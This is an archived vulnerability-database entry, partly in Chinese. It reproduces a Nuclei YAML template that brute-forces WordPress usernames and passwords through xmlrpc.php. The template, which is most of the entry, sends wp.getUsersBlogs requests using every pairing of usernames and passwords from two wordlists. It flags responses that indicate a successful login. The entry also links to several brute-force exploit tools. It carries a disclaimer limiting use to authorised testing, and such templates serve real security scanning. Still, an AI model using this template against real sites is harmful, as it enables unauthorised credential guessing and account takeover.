---
title: 'wordpress-xmlrpc-brute-force: Wordpress XMLRPC.php username and password Bruteforcer'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: wordpress
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-xmlrpc-brute-force.yaml
biupoc_url: https://poc.biu.life/ti/uuzGBe977ch1G_sTxDg5WoVZrufJUewpGZKduukj-hTIqeOnZKHuYYc3dPHvBTzTsBoYGgBvBuleZQgpKa_HY-wiHGRfBfCwx4MAyXsE9IKk5Q7W2kvjmO7wAXHr_Yk_
references:
- https://github.com/1N3/Wordpress-XMLRPC-Brute-Force-Exploit
- https://github.com/TrixSec/Brute-XMLRPC
- https://github.com/MadExploits/WP-XMLRPC
- https://github.com/DavidWittman/wpxmlrpcbrute
- https://hackers-arise.com/web-app-hacking-part-6-exploiting-xmlrpc-for-bruteforcing-wordpress-sites/
- https://gist.github.com/0b939a9ed5103b051f5c81fa01789792
- https://nitesculucian.github.io/2019/07/02/exploiting-the-xmlrpc-php-on-all-wordpress-versions/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-xml-rpc-authentication-brute-force
- https://blog.cloudflare.com/a-look-at-the-new-wordpress-brute-force-amplification-attack/
- https://www.wordfence.com/blog/2015/10/wordpress-xml-rpc-brute-force-attacks-amplification-multiple-logins/
---

# wordpress-xmlrpc-brute-force: Wordpress XMLRPC.php username and password Bruteforcer

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uuzGBe977ch1G_sTxDg5WoVZrufJUewpGZKduukj-hTIqeOnZKHuYYc3dPHvBTzTsBoYGgBvBuleZQgpKa_HY-wiHGRfBfCwx4MAyXsE9IKk5Q7W2kvjmO7wAXHr_Yk_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wordpress
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

This template bruteforces username and passwords through xmlrpc.php being available.

## PoC

```yaml
id: wordpress-xmlrpc-brute-force

info:
  name: Wordpress XMLRPC.php username and password Bruteforcer
  author: Exid
  severity: high
  description: This template bruteforces username and passwords through xmlrpc.php being available.
  reference:
    - https://bugdasht.ir/reports/3c6841c0-ae4c-11eb-a510-517171a9198c
    - https://www.acunetix.com/vulnerabilities/web/wordpress-xml-rpc-authentication-brute-force/
  metadata:
    max-request: 276
  tags: wordpress,php,xmlrpc,fuzz,vuln

http:
  - raw:
      - |
        POST /xmlrpc.php HTTP/1.1
        Host: {{Hostname}}
        Content-Length: 235

        <?xml version="1.0" encoding="UTF-8"?>
         <methodCall>
           <methodName>wp.getUsersBlogs</methodName>
           <params>
             <param>
               <value>{{username}}</value>
             </param>
               <param>
             <value>{{password}}</value>
               </param>
           </params>
         </methodCall>

    attack: clusterbomb
    payloads:
      username: helpers/wordlists/wp-users.txt
      password: helpers/wordlists/wp-passwords.txt

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: body
        words:
          - 'url'
          - 'xmlrpc'
          - 'isAdmin'
        condition: and
# digest: 4a0a00473045022100f3985c1b023e44971f87a2c5ad98728da6bc2ceb34c71383ea22af1d3bfafb8e022004da4e1aac71abc24307ebaf70c5b890a7047a4820933cacd3332071402413bb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wordpress-xmlrpc-brute-force-wordpress-xmlrpc-php-username-and-password-bruteforcer.yaml`](../../pocs/2025/2025_wordpress-xmlrpc-brute-force-wordpress-xmlrpc-php-username-and-password-bruteforcer.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-xmlrpc-brute-force.yaml
- https://github.com/1N3/Wordpress-XMLRPC-Brute-Force-Exploit
- https://github.com/TrixSec/Brute-XMLRPC
- https://github.com/MadExploits/WP-XMLRPC
- https://github.com/DavidWittman/wpxmlrpcbrute
- https://hackers-arise.com/web-app-hacking-part-6-exploiting-xmlrpc-for-bruteforcing-wordpress-sites/
- https://gist.github.com/0b939a9ed5103b051f5c81fa01789792
- https://nitesculucian.github.io/2019/07/02/exploiting-the-xmlrpc-php-on-all-wordpress-versions/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-xml-rpc-authentication-brute-force
- https://blog.cloudflare.com/a-look-at-the-new-wordpress-brute-force-amplification-attack/
- https://www.wordfence.com/blog/2015/10/wordpress-xml-rpc-brute-force-attacks-amplification-multiple-logins/
